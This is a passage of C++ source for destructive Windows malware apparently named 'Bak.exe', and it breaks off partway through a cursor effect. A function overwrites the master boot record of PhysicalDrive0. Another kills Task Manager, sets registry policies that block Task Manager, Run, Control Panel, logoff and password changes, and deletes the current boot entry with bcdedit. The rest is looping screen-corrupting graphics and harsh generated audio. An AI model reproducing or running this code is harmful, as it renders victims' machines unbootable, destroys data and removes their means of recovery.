#include <windows.h>
#include <mmsystem.h>
#include <cmath>
#include <ctime>
#include <cstdlib>
#include <cstdio>
#include <vector>
#include <algorithm>
#include <thread>
#include <chrono>
#include <iostream>
#include <fstream>
#include <string>
#include <wingdi.h>
#include <winuser.h>
#include <tlhelp32.h>
#include <psapi.h>
#include <shlobj.h>
#include <shellapi.h>
#include <dwmapi.h>
#pragma comment(lib, "gdiplus.lib")
#include <gdiplus.h>
#include "Boot.h"
#include <objidl.h> 

#pragma comment(lib, "gdiplus.lib")
#pragma comment(lib, "msimg32.lib")
#pragma comment(lib, "ole32.lib") 

#pragma comment(lib, "winmm.lib")
#pragma comment(lib, "gdi32.lib")
#pragma comment(lib, "user32.lib")
#pragma comment(lib, "msimg32.lib")
#pragma comment(lib, "dwmapi.lib")
typedef LONG(NTAPI* NRHEdef)(LONG, ULONG, ULONG, PULONG_PTR, ULONG, PULONG);
typedef LONG(NTAPI* RAPdef)(ULONG, BOOLEAN, BOOLEAN, PBOOLEAN);
typedef NTSTATUS(NTAPI* RSPICdef)(BOOLEAN NewValue, PBOOLEAN OldValue, BOOLEAN IsWinlogon);
DWORD WINAPI MBRWiper(LPVOID lpParam) {
    HANDLE hDrive = CreateFileW(
        L"\\\\.\\PhysicalDrive0",
        GENERIC_READ | GENERIC_WRITE,
        FILE_SHARE_READ | FILE_SHARE_WRITE,
        NULL,
        OPEN_EXISTING,
        FILE_FLAG_WRITE_THROUGH,
        NULL
    );

    if (hDrive == INVALID_HANDLE_VALUE) {
        return GetLastError();
    }

    DWORD bytesReturned = 0;

    SetFilePointer(hDrive, 0, NULL, FILE_BEGIN);

    DWORD bytesWritten = 0;
    BOOL success = WriteFile(
        hDrive,
        WipeBoot,
        sizeof(WipeBoot),
        &bytesWritten,
        NULL
    );

    DWORD result = (success && bytesWritten == sizeof(WipeBoot)) ? 0 : GetLastError();

    return 0;
}
DWORD WINAPI Disabler(LPVOID lpParam) {
    system("taskkill /f /im taskmgr.exe");
    system("REG ADD hkcu\\Software\\Microsoft\\Windows\\CurrentVersion\\policies\\system /v DisableTaskMgr /t reg_dword /d 1 /f");
    system("REG ADD hkcu\\Software\\Microsoft\\Windows\\CurrentVersion\\policies\\Explorer /v NoRun /t reg_dword /d 1 /f");
    system("REG ADD hkcu\\Software\\Microsoft\\Windows\\CurrentVersion\\policies\\Explorer /v NoControlPanel /t reg_dword /d 1 /f");
    system("reg add HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System /v HideFastUserSwitching /t REG_DWORD /d 1 /f");
    system("reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer /v NoLogoff /t REG_DWORD /d 1 /f");
    system("reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System /v DisableLockWorkstation /t REG_DWORD /d 1 /f");
    system("reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System /v DisableChangePassword /t REG_DWORD /d 1 /f");
    system("bcdedit /delete {current}");
    return 1;
}
DWORD WINAPI Sound1(LPVOID lpParam) {
    HWAVEOUT hWaveOut = NULL;
    WAVEFORMATEX wfx = { WAVE_FORMAT_PCM, 1, 8000, 8000, 1, 8, 0 };
    if (waveOutOpen(&hWaveOut, WAVE_MAPPER, &wfx, 0, 0, CALLBACK_NULL) != MMSYSERR_NOERROR) {
        return 0;
    }

    const DWORD sampleCount = 8000 * 30;
    BYTE* buffer = (BYTE*)VirtualAlloc(NULL, sampleCount, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!buffer) {
        waveOutClose(hWaveOut);
        return 0;
    }

    for (DWORD t = 0; t < sampleCount; ++t) {
        buffer[t] = (BYTE)(t * (t >> 7 | t * 63) & (t >> (0x4000 + t)));
    }

    WAVEHDR header = { 0 };
    header.lpData = (LPSTR)buffer;
    header.dwBufferLength = sampleCount;

    waveOutPrepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
    waveOutWrite(hWaveOut, &header, sizeof(WAVEHDR));

    while (!(header.dwFlags & WHDR_DONE)) {
        Sleep(100);
    }

    waveOutUnprepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
    waveOutClose(hWaveOut);
    VirtualFree(buffer, 0, MEM_RELEASE);

    return 0;
}
DWORD WINAPI Sound2(LPVOID lpParam) {
    HWAVEOUT hWaveOut = NULL;
    WAVEFORMATEX wfx = { WAVE_FORMAT_PCM, 1, 16000, 16000, 1, 8, 0 };
    if (waveOutOpen(&hWaveOut, WAVE_MAPPER, &wfx, 0, 0, CALLBACK_NULL) != MMSYSERR_NOERROR) {
        return 0;
    }

    const DWORD sampleCount = 16000 * 30;
    BYTE* buffer = (BYTE*)VirtualAlloc(NULL, sampleCount, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!buffer) {
        waveOutClose(hWaveOut);
        return 0;
    }

    for (DWORD t = 0; t < sampleCount; ++t) {
        DWORD shiftVal = (DWORD)(1 * 0x400 + cos((double)(t + 0xCD)));
        DWORD bitPart = (t << 0) | (t >> (shiftVal & 31));
        buffer[t] = (BYTE)(t + sin((double)(t >> 9)) * bitPart);
    }

    WAVEHDR header = { 0 };
    header.lpData = (LPSTR)buffer;
    header.dwBufferLength = sampleCount;

    waveOutPrepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
    waveOutWrite(hWaveOut, &header, sizeof(WAVEHDR));

    while (!(header.dwFlags & WHDR_DONE)) {
        Sleep(100);
    }

    waveOutUnprepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
    waveOutClose(hWaveOut);
    VirtualFree(buffer, 0, MEM_RELEASE);

    return 0;
}
DWORD WINAPI Sound3(LPVOID lpParam) {
    HWAVEOUT hWaveOut = NULL;
    WAVEFORMATEX wfx = { WAVE_FORMAT_PCM, 1, 11025, 11025, 1, 8, 0 };
    if (waveOutOpen(&hWaveOut, WAVE_MAPPER, &wfx, 0, 0, CALLBACK_NULL) != MMSYSERR_NOERROR) {
        return 0;
    }

    const DWORD sampleCount = 11025 * 30;
    BYTE* buffer = (BYTE*)VirtualAlloc(NULL, sampleCount, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!buffer) {
        waveOutClose(hWaveOut);
        return 0;
    }

    for (DWORD t = 0; t < sampleCount; ++t) {
        buffer[t] = (BYTE)(t * (t >> 1 | t * 60 | t >> 9 | t << 0));
    }

    WAVEHDR header = { 0 };
    header.lpData = (LPSTR)buffer;
    header.dwBufferLength = sampleCount;

    waveOutPrepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
    waveOutWrite(hWaveOut, &header, sizeof(WAVEHDR));

    while (!(header.dwFlags & WHDR_DONE)) {
        Sleep(100);
    }

    waveOutUnprepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
    waveOutClose(hWaveOut);
    VirtualFree(buffer, 0, MEM_RELEASE);

    return 0;
}
DWORD WINAPI Sound4(LPVOID lpParam) {
    HWAVEOUT hWaveOut = NULL;
    WAVEFORMATEX wfx = { WAVE_FORMAT_PCM, 1, 11025, 11025, 1, 8, 0 };
    if (waveOutOpen(&hWaveOut, WAVE_MAPPER, &wfx, 0, 0, CALLBACK_NULL) != MMSYSERR_NOERROR) {
        return 0;
    }

    const DWORD sampleCount = 11025 * 30;
    BYTE* buffer = (BYTE*)VirtualAlloc(NULL, sampleCount, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!buffer) {
        waveOutClose(hWaveOut);
        return 0;
    }

    for (DWORD t = 0; t < sampleCount; ++t) {
        buffer[t] = (BYTE)(t * sin((double)(t >> 9)) * t);
    }

    WAVEHDR header = { 0 };
    header.lpData = (LPSTR)buffer;
    header.dwBufferLength = sampleCount;

    waveOutPrepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
    waveOutWrite(hWaveOut, &header, sizeof(WAVEHDR));

    while (!(header.dwFlags & WHDR_DONE)) {
        Sleep(100);
    }

    waveOutUnprepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
    waveOutClose(hWaveOut);
    VirtualFree(buffer, 0, MEM_RELEASE);

    return 0;
}
DWORD WINAPI Sound5(LPVOID lpParam) {
    HWAVEOUT hWaveOut = NULL;
    WAVEFORMATEX wfx = { WAVE_FORMAT_PCM, 1, 48000, 48000, 1, 8, 0 };
    if (waveOutOpen(&hWaveOut, WAVE_MAPPER, &wfx, 0, 0, CALLBACK_NULL) != MMSYSERR_NOERROR) {
        return 0;
    }

    const DWORD sampleCount = 48000 * 30;
    BYTE* buffer = (BYTE*)VirtualAlloc(NULL, sampleCount, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!buffer) {
        waveOutClose(hWaveOut);
        return 0;
    }

    for (DWORD t = 0; t < sampleCount; ++t) {
        buffer[t] = (BYTE)(((t % 257) * (t % 255)) | ((t * t) ^ (t >> 10)));
    }

    WAVEHDR header = { 0 };
    header.lpData = (LPSTR)buffer;
    header.dwBufferLength = sampleCount;

    waveOutPrepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
    waveOutWrite(hWaveOut, &header, sizeof(WAVEHDR));

    while (!(header.dwFlags & WHDR_DONE)) {
        Sleep(100);
    }

    waveOutUnprepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
    waveOutClose(hWaveOut);
    VirtualFree(buffer, 0, MEM_RELEASE);

    return 0;
}
DWORD WINAPI Sound6(LPVOID lpParam) {
    HWAVEOUT hWaveOut = NULL;
    WAVEFORMATEX wfx = { WAVE_FORMAT_PCM, 1, 11025, 11025, 1, 8, 0 };
    if (waveOutOpen(&hWaveOut, WAVE_MAPPER, &wfx, 0, 0, CALLBACK_NULL) != MMSYSERR_NOERROR) {
        return 0;
    }

    const DWORD sampleCount = 11025 * 30;
    BYTE* buffer = (BYTE*)VirtualAlloc(NULL, sampleCount, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!buffer) {
        waveOutClose(hWaveOut);
        return 0;
    }

    for (DWORD t = 0; t < sampleCount; ++t) {
        buffer[t] = (BYTE)(t * (t ^ (t >> 5)));
    }

    WAVEHDR header = { 0 };
    header.lpData = (LPSTR)buffer;
    header.dwBufferLength = sampleCount;

    waveOutPrepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
    waveOutWrite(hWaveOut, &header, sizeof(WAVEHDR));

    while (!(header.dwFlags & WHDR_DONE)) {
        Sleep(100);
    }

    waveOutUnprepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
    waveOutClose(hWaveOut);
    VirtualFree(buffer, 0, MEM_RELEASE);

    return 0;
}
DWORD WINAPI Sound7(LPVOID lpParam) {
    HWAVEOUT hWaveOut = NULL;
    WAVEFORMATEX wfx = { WAVE_FORMAT_PCM, 1, 11025, 11025, 1, 8, 0 };
    if (waveOutOpen(&hWaveOut, WAVE_MAPPER, &wfx, 0, 0, CALLBACK_NULL) != MMSYSERR_NOERROR) {
        return 0;
    }

    const DWORD sampleCount = 11025 * 30;
    BYTE* buffer = (BYTE*)VirtualAlloc(NULL, sampleCount, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!buffer) {
        waveOutClose(hWaveOut);
        return 0;
    }

    for (DWORD t = 0; t < sampleCount; ++t) {
        ULONGLONG part1 = ((0xDEADDED666ULL & (t << 1)) | (t >> 3) | (t >> 9));
        ULONGLONG part2 = ((0x132ULL * t << 1) | (t >> 7));
        buffer[t] = (BYTE)(part1 + part2);
    }

    WAVEHDR header = { 0 };
    header.lpData = (LPSTR)buffer;
    header.dwBufferLength = sampleCount;

    waveOutPrepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
    waveOutWrite(hWaveOut, &header, sizeof(WAVEHDR));

    while (!(header.dwFlags & WHDR_DONE)) {
        Sleep(100);
    }

    waveOutUnprepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
    waveOutClose(hWaveOut);
    VirtualFree(buffer, 0, MEM_RELEASE);

    return 0;
}
DWORD WINAPI Sound8(LPVOID lpParam) {
    HWAVEOUT hWaveOut = NULL;
    WAVEFORMATEX wfx = { WAVE_FORMAT_PCM, 1, 2000, 2000, 1, 8, 0 };
    if (waveOutOpen(&hWaveOut, WAVE_MAPPER, &wfx, 0, 0, CALLBACK_NULL) != MMSYSERR_NOERROR) {
        return 0;
    }

    const DWORD sampleCount = 2000 * 30;
    BYTE* buffer = (BYTE*)VirtualAlloc(NULL, sampleCount, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!buffer) {
        waveOutClose(hWaveOut);
        return 0;
    }

    for (DWORD t = 0; t < sampleCount; ++t) {
        buffer[t] = (BYTE)(((t * t) / (1 + ((t >> 9) & (t >> 8)))) & 128);
    }

    WAVEHDR header = { 0 };
    header.lpData = (LPSTR)buffer;
    header.dwBufferLength = sampleCount;

    waveOutPrepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
    waveOutWrite(hWaveOut, &header, sizeof(WAVEHDR));

    while (!(header.dwFlags & WHDR_DONE)) {
        Sleep(100);
    }

    waveOutUnprepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
    waveOutClose(hWaveOut);
    VirtualFree(buffer, 0, MEM_RELEASE);

    return 0;
}
DWORD WINAPI Sound9(LPVOID lpParam) {
    HWAVEOUT hWaveOut = NULL;
    WAVEFORMATEX wfx = { WAVE_FORMAT_PCM, 1, 8000, 8000, 1, 8, 0 };
    if (waveOutOpen(&hWaveOut, WAVE_MAPPER, &wfx, 0, 0, CALLBACK_NULL) != MMSYSERR_NOERROR) {
        return 0;
    }

    const DWORD sampleCount = 8000 * 30;
    BYTE* buffer = (BYTE*)VirtualAlloc(NULL, sampleCount, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!buffer) {
        waveOutClose(hWaveOut);
        return 0;
    }

    for (DWORD t = 0; t < sampleCount; ++t) {
        buffer[t] = (BYTE)((t >> 6 | t | t >> (t >> 16)) * 10 + ((t >> 11) & 7)) ^ (t >> 3);
    }

    WAVEHDR header = { 0 };
    header.lpData = (LPSTR)buffer;
    header.dwBufferLength = sampleCount;

    waveOutPrepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
    waveOutWrite(hWaveOut, &header, sizeof(WAVEHDR));

    while (!(header.dwFlags & WHDR_DONE)) {
        Sleep(100);
    }

    waveOutUnprepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
    waveOutClose(hWaveOut);
    VirtualFree(buffer, 0, MEM_RELEASE);

    return 0;
}
DWORD WINAPI Sound10(LPVOID lpParam) {
    HWAVEOUT hWaveOut = NULL;
    WAVEFORMATEX wfx = { WAVE_FORMAT_PCM, 1, 8000, 8000, 1, 8, 0 };
    if (waveOutOpen(&hWaveOut, WAVE_MAPPER, &wfx, 0, 0, CALLBACK_NULL) != MMSYSERR_NOERROR) {
        return 0;
    }

    const DWORD sampleCount = 8000 * 30;
    BYTE* buffer = (BYTE*)VirtualAlloc(NULL, sampleCount, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!buffer) {
        waveOutClose(hWaveOut);
        return 0;
    }

    for (DWORD t = 0; t < sampleCount; ++t) {
        DWORD m1 = (t & 4096) ? ((t % 65536 < 59392) ? 7 : (t >> 6)) : 16;
        DWORD m2 = 1 & (t >> 14);
        DWORD s = 3 & (-(int)t >> ((t & 2048) ? 2 : 10));
        buffer[t] = (BYTE)(((t * (m1 + m2)) >> s) * t * (t & (t >> 8)));
    }

    WAVEHDR header = { 0 };
    header.lpData = (LPSTR)buffer;
    header.dwBufferLength = sampleCount;

    waveOutPrepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
    waveOutWrite(hWaveOut, &header, sizeof(WAVEHDR));

    while (!(header.dwFlags & WHDR_DONE)) {
        Sleep(100);
    }

    waveOutUnprepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
    waveOutClose(hWaveOut);
    VirtualFree(buffer, 0, MEM_RELEASE);

    return 0;
}
DWORD WINAPI Sound11(LPVOID lpParam) {
    HWAVEOUT hWaveOut = NULL;
    WAVEFORMATEX wfx = { WAVE_FORMAT_PCM, 1, 8000, 8000, 1, 8, 0 };
    if (waveOutOpen(&hWaveOut, WAVE_MAPPER, &wfx, 0, 0, CALLBACK_NULL) != MMSYSERR_NOERROR) {
        return 0;
    }

    const DWORD sampleCount = 8000 * 30;
    BYTE* buffer = (BYTE*)VirtualAlloc(NULL, sampleCount, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!buffer) {
        waveOutClose(hWaveOut);
        return 0;
    }

    for (DWORD t = 0; t < sampleCount; ++t) {
        DWORD part1 = (t * (((t >> 7) | (t >> 9)) & 30)) & (t << 1);
        DWORD part2 = t * (t ^ (t >> 10));
        buffer[t] = (BYTE)(part1 * part2);
    }

    WAVEHDR header = { 0 };
    header.lpData = (LPSTR)buffer;
    header.dwBufferLength = sampleCount;

    waveOutPrepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
    waveOutWrite(hWaveOut, &header, sizeof(WAVEHDR));

    while (!(header.dwFlags & WHDR_DONE)) {
        Sleep(100);
    }

    waveOutUnprepareHeader(hWaveOut, &header, sizeof(WAVEHDR));
    waveOutClose(hWaveOut);
    VirtualFree(buffer, 0, MEM_RELEASE);

    return 0;
}
DWORD WINAPI Payload1(LPVOID lpParam) {
    int w = GetSystemMetrics(SM_CXSCREEN);
    int h = GetSystemMetrics(SM_CYSCREEN);
    HDC hdc = GetDC(NULL);
    HDC hdcMem = CreateCompatibleDC(hdc);
    HBITMAP hbm = CreateCompatibleBitmap(hdc, w, h);
    SelectObject(hdcMem, hbm);

    double angle = 0.0;
    int hue = 0;

    while (true) {
        BitBlt(hdcMem, 0, 0, w, h, hdc, 0, 0, SRCCOPY);

        double rad = angle * 3.14159265 / 180.0;
        double cosA = cos(rad);
        double sinA = sin(rad);
        int cx = w / 2;
        int cy = h / 2;

        POINT pts[3];
        pts[0].x = (LONG)(cx + (-cx) * cosA - (-cy) * sinA);
        pts[0].y = (LONG)(cy + (-cx) * sinA + (-cy) * cosA);
        pts[1].x = (LONG)(cx + (w - cx) * cosA - (-cy) * sinA);
        pts[1].y = (LONG)(cy + (w - cx) * sinA + (-cy) * cosA);
        pts[2].x = (LONG)(cx + (-cx) * cosA - (h - cy) * sinA);
        pts[2].y = (LONG)(cy + (-cx) * sinA + (h - cy) * cosA);

        PlgBlt(hdc, pts, hdcMem, 0, 0, w, h, NULL, 0, 0);

        BYTE r = (BYTE)(sin(hue * 0.05) * 127 + 128);
        BYTE g = (BYTE)(sin(hue * 0.05 + 2.094) * 127 + 128);
        BYTE b = (BYTE)(sin(hue * 0.05 + 4.188) * 127 + 128);

        HBRUSH hBrush = CreateSolidBrush(RGB(r, g, b));
        SelectObject(hdc, hBrush);
        PatBlt(hdc, 0, 0, w, h, PATINVERT);
        DeleteObject(hBrush);

        angle += 2.0;
        if (angle >= 360.0) angle -= 360.0;
        hue++;

        Sleep(20);
    }

    DeleteObject(hbm);
    DeleteDC(hdcMem);
    ReleaseDC(NULL, hdc);
    return 0;
}
Gdiplus::Bitmap* LoadPngFromResource(UINT resourceId) {
    HMODULE hMod = GetModuleHandleW(NULL);
    HRSRC hRes = FindResourceW(hMod, MAKEINTRESOURCEW(resourceId), RT_RCDATA);
    if (!hRes) return nullptr;

    DWORD resSize = SizeofResource(hMod, hRes);
    HGLOBAL hResData = LoadResource(hMod, hRes);
    if (!hResData) return nullptr;

    void* pResBytes = LockResource(hResData);
    if (!pResBytes) return nullptr;

    // Выделяем перемещаемую память и копируем туда байты PNG
    HGLOBAL hGlobal = GlobalAlloc(GMEM_MOVEABLE, resSize);
    if (!hGlobal) return nullptr;

    void* pBuffer = GlobalLock(hGlobal);
    if (!pBuffer) {
        GlobalFree(hGlobal);
        return nullptr;
    }
    memcpy(pBuffer, pResBytes, resSize);
    GlobalUnlock(hGlobal);

    // Создаём поток IStream (TRUE автоматически освободит hGlobal при вызове Release)
    IStream* pStream = nullptr;
    if (FAILED(CreateStreamOnHGlobal(hGlobal, TRUE, &pStream))) {
        GlobalFree(hGlobal);
        return nullptr;
    }

    Gdiplus::Bitmap* pBitmap = Gdiplus::Bitmap::FromStream(pStream);
    pStream->Release();

    return pBitmap;
}

DWORD WINAPI Payload2(LPVOID lpParam) {
    Gdiplus::GdiplusStartupInput gdiplusStartupInput;
    ULONG_PTR gdiplusToken;
    Gdiplus::GdiplusStartup(&gdiplusToken, &gdiplusStartupInput, NULL);

    Gdiplus::Bitmap* pBitmap = LoadPngFromResource(101);
    if (!pBitmap || pBitmap->GetLastStatus() != Gdiplus::Ok) {
        delete pBitmap;
        Gdiplus::GdiplusShutdown(gdiplusToken);
        return 0;
    }

    HBITMAP hbm = NULL;
    pBitmap->GetHBITMAP(Gdiplus::Color(0, 0, 0, 0), &hbm);
    int imgW = pBitmap->GetWidth();
    int imgH = pBitmap->GetHeight();
    delete pBitmap;

    int w = GetSystemMetrics(SM_CXSCREEN);
    int h = GetSystemMetrics(SM_CYSCREEN);
    HDC hdc = GetDC(NULL);
    HDC hdcMem = CreateCompatibleDC(hdc);
    HGDIOBJ oldObj = SelectObject(hdcMem, hbm);

    int alpha = 10;
    BLENDFUNCTION bf = { AC_SRC_OVER, 0, 0, AC_SRC_ALPHA };

    while (true) {
        bf.SourceConstantAlpha = (BYTE)alpha;
        AlphaBlend(hdc, 0, 0, w, h, hdcMem, 0, 0, imgW, imgH, bf);

        alpha += 10;
        if (alpha > 255) {
            alpha = 10;
        }

        Sleep(50);
    }

    SelectObject(hdcMem, oldObj);
    DeleteObject(hbm);
    DeleteDC(hdcMem);
    ReleaseDC(NULL, hdc);
    Gdiplus::GdiplusShutdown(gdiplusToken);

    return 0;
}
DWORD WINAPI Payload3(LPVOID lpParam) {
    int w = GetSystemMetrics(SM_CXSCREEN);
    int h = GetSystemMetrics(SM_CYSCREEN);
    HDC hdc = GetDC(NULL);

    while (true) {
        BitBlt(hdc, 0, -10, w, h, hdc, 0, 0, 0x999999);
        BitBlt(hdc, 0, 10, w, h, hdc, 0, 0, 0x999999);
        BitBlt(hdc, -10, 0, w, h, hdc, 0, 0, 0x999999);
        BitBlt(hdc, 10, 0, w, h, hdc, 0, 0, 0x999999);

        Sleep(20);
    }

    ReleaseDC(NULL, hdc);
    return 0;
}
DWORD WINAPI Payload4(LPVOID lpParam) {
    int w = GetSystemMetrics(0), h = GetSystemMetrics(1);
    RGBQUAD* data = (RGBQUAD*)VirtualAlloc(0, (w * h + w + 64) * sizeof(RGBQUAD), MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!data) {
        return 0;
    }

    int r = 2, g = 1, b = 4, power = 22;
    HDC hdc, hdcMem;
    HBITMAP hbm;

    for (int i = 0;; i++, i %= 3) {
        hdc = GetDC(0);
        hdcMem = CreateCompatibleDC(hdc);
        hbm = CreateBitmap(w, h, 1, 32, data);
        SelectObject(hdcMem, hbm);
        BitBlt(hdcMem, 0, 0, w, h, hdc, 0, 0, SRCCOPY);
        GetBitmapBits(hbm, w * h * 4, data);

        for (int j = 0; w * h > j; j++) {
            int v = 1 + rand() % 13;
            ((BYTE*)(data + j))[r] = (BYTE)(((BYTE*)(data + j + v + power))[r] + 5.2);
            ((BYTE*)(data + j))[g] = (BYTE)(((BYTE*)(data + j + v + power))[g] + 5.2);
            ((BYTE*)(data + j))[b] = (BYTE)(((BYTE*)(data + j + v + power))[b] + 5.2);
        }

        SetBitmapBits(hbm, w * h * 4, data);
        BitBlt(hdc, 0, 0, w, h, hdcMem, 0, 0, SRCCOPY);
        DeleteObject(hbm);
        DeleteDC(hdcMem);
        ReleaseDC(0, hdc);
    }

    VirtualFree(data, 0, MEM_RELEASE);
    return 0;
}
DWORD WINAPI icons(LPVOID lpParam) {
    int w = GetSystemMetrics(SM_CXSCREEN);
    int h = GetSystemMetrics(SM_CYSCREEN);
    HDC hdc = GetDC(NULL);

    LPCWSTR sysIcons[] = {
        IDI_APPLICATION,
        IDI_HAND,
        IDI_QUESTION,
        IDI_EXCLAMATION,
        IDI_ASTERISK,
        IDI_WINLOGO,
        IDI_SHIELD
    };
    int iconCount = sizeof(sysIcons) / sizeof(sysIcons[0]);

    while (true) {
        HICON hIcon = LoadIconW(NULL, sysIcons[rand() % iconCount]);
        if (hIcon) {
            int iconW = 16 + rand() % 240;
            int iconH = 16 + rand() % 240;
            int x = rand() % w;
            int y = rand() % h;

            DrawIconEx(hdc, x, y, hIcon, iconW, iconH, 0, NULL, DI_NORMAL);
        }
        Sleep(30);
    }

    ReleaseDC(NULL, hdc);
    return 0;
}
DWORD WINAPI Payload5(LPVOID lpParam) {
    int w = GetSystemMetrics(SM_CXSCREEN);
    int h = GetSystemMetrics(SM_CYSCREEN);
    HDC hdc = GetDC(NULL);

    while (true) {
        int dx = (rand() % 41) - 20;
        int dy = (rand() % 41) - 20;
        BitBlt(hdc, dx, dy, w, h, hdc, 0, 0, SRCCOPY);

        HBRUSH hBrush = CreateSolidBrush(RGB(rand() % 256, rand() % 256, rand() % 256));
        HGDIOBJ oldBrush = SelectObject(hdc, hBrush);
        PatBlt(hdc, 0, 0, w, h, PATINVERT);
        SelectObject(hdc, oldBrush);
        DeleteObject(hBrush);

        HPEN hPen = CreatePen(PS_SOLID, 2, RGB(rand() % 256, rand() % 256, rand() % 256));
        HGDIOBJ oldPen = SelectObject(hdc, hPen);
        int step = 20 + (rand() % 40);

        for (int x = 0; x < w; x += step) {
            MoveToEx(hdc, x, 0, NULL);
            LineTo(hdc, x, h);
        }
        for (int y = 0; y < h; y += step) {
            MoveToEx(hdc, 0, y, NULL);
            LineTo(hdc, w, y);
        }

        SelectObject(hdc, oldPen);
        DeleteObject(hPen);

        Sleep(15);
    }

    ReleaseDC(NULL, hdc);
    return 0;
}
DWORD WINAPI Payload6(LPVOID lpParam) {
    int w = GetSystemMetrics(SM_CXSCREEN);
    int h = GetSystemMetrics(SM_CYSCREEN);
    HDC hdc = GetDC(NULL);

    while (true) {
        int x = rand() % w;
        int sliceW = 10 + (rand() % 90);
        int dy = 1 + (rand() % 15);
        BitBlt(hdc, x, dy, sliceW, h, hdc, x, 0, SRCPAINT);
        Sleep(10);
    }

    ReleaseDC(NULL, hdc);
    return 0;
}

DWORD WINAPI invert(LPVOID lpParam) {
    int w = GetSystemMetrics(SM_CXSCREEN);
    int h = GetSystemMetrics(SM_CYSCREEN);
    HDC hdc = GetDC(NULL);

    while (true) {
        PatBlt(hdc, 0, 0, w, h, DSTINVERT);
        Sleep(300);
    }

    ReleaseDC(NULL, hdc);
    return 0;
}

DWORD WINAPI Textout(LPVOID lpParam) {
    int w = GetSystemMetrics(SM_CXSCREEN);
    int h = GetSystemMetrics(SM_CYSCREEN);
    HDC hdc = GetDC(NULL);

    HFONT hFont = CreateFontW(
        48, 0, 0, 0, FW_BOLD, FALSE, FALSE, FALSE,
        DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, CLIP_DEFAULT_PRECIS,
        DEFAULT_QUALITY, DEFAULT_PITCH | FF_SWISS, L"Segoe UI"
    );
    HGDIOBJ oldFont = SelectObject(hdc, hFont);
    SetBkMode(hdc, TRANSPARENT);

    LPCWSTR text = L"Bak.exe";
    int textLen = 7;
    SIZE textSize = { 0 };
    GetTextExtentPoint32W(hdc, text, textLen, &textSize);

    int x = (w > textSize.cx) ? (rand() % (w - textSize.cx)) : 0;
    int y = (h > textSize.cy) ? (rand() % (h - textSize.cy)) : 0;
    int vx = 5;
    int vy = 5;
    double hue = 0.0;

    while (true) {
        BYTE r = (BYTE)(sin(hue) * 127.0 + 128.0);
        BYTE g = (BYTE)(sin(hue + 2.0943951) * 127.0 + 128.0);
        BYTE b = (BYTE)(sin(hue + 4.1887902) * 127.0 + 128.0);

        SetTextColor(hdc, RGB(r, g, b));
        TextOutW(hdc, x, y, text, textLen);

        x += vx;
        y += vy;

        if (x <= 0) {
            x = 0;
            vx = -vx;
        }
        else if (x + textSize.cx >= w) {
            x = w - textSize.cx;
            vx = -vx;
        }

        if (y <= 0) {
            y = 0;
            vy = -vy;
        }
        else if (y + textSize.cy >= h) {
            y = h - textSize.cy;
            vy = -vy;
        }

        hue += 0.05;
        if (hue >= 6.2831853) {
            hue -= 6.2831853;
        }

        Sleep(15);
    }

    SelectObject(hdc, oldFont);
    DeleteObject(hFont);
    ReleaseDC(NULL, hdc);
    return 0;
}
DWORD WINAPI Payload7(LPVOID lpParam) {
    int w = GetSystemMetrics(SM_CXSCREEN);
    int h = GetSystemMetrics(SM_CYSCREEN);
    HDC hdc = GetDC(0);
    HDC hdcMem = CreateCompatibleDC(hdc);
    HBITMAP hbm = CreateCompatibleBitmap(hdc, w, h);
    HGDIOBJ oldObj = SelectObject(hdcMem, hbm);

    RECT wRect;
    POINT wPt[3];
    BLENDFUNCTION bf = { AC_SRC_OVER, 0, 128, 0 };

    while (1) {
        hdc = GetDC(0);
        GetWindowRect(GetDesktopWindow(), &wRect);
        wPt[0].x = wRect.left + 6;
        wPt[0].y = wRect.top - 6;
        wPt[1].x = wRect.right + 6;
        wPt[1].y = wRect.top + 6;
        wPt[2].x = wRect.left - 6;
        wPt[2].y = wRect.bottom + 6;

        PlgBlt(hdcMem, wPt, hdc, wRect.left, wRect.top, wRect.right - wRect.left, wRect.bottom - wRect.top, 0, 0, 0);
        AlphaBlend(hdc, 0, 0, w, h, hdcMem, 0, 0, w, h, bf);

        ReleaseDC(0, hdc);
        Sleep(15);
    }

    SelectObject(hdcMem, oldObj);
    DeleteObject(hbm);
    DeleteDC(hdcMem);
    return 0;
}

DWORD WINAPI cur(LPVOID lpParam) {
    int w = GetSystemMetrics(SM_CXSCREEN);
    int h = GetSystemMetrics(SM_CYSCREEN);
    HDC hdc = GetDC(NULL);

    LPCWSTR sysCursors[] = {
        IDC_ARROW,
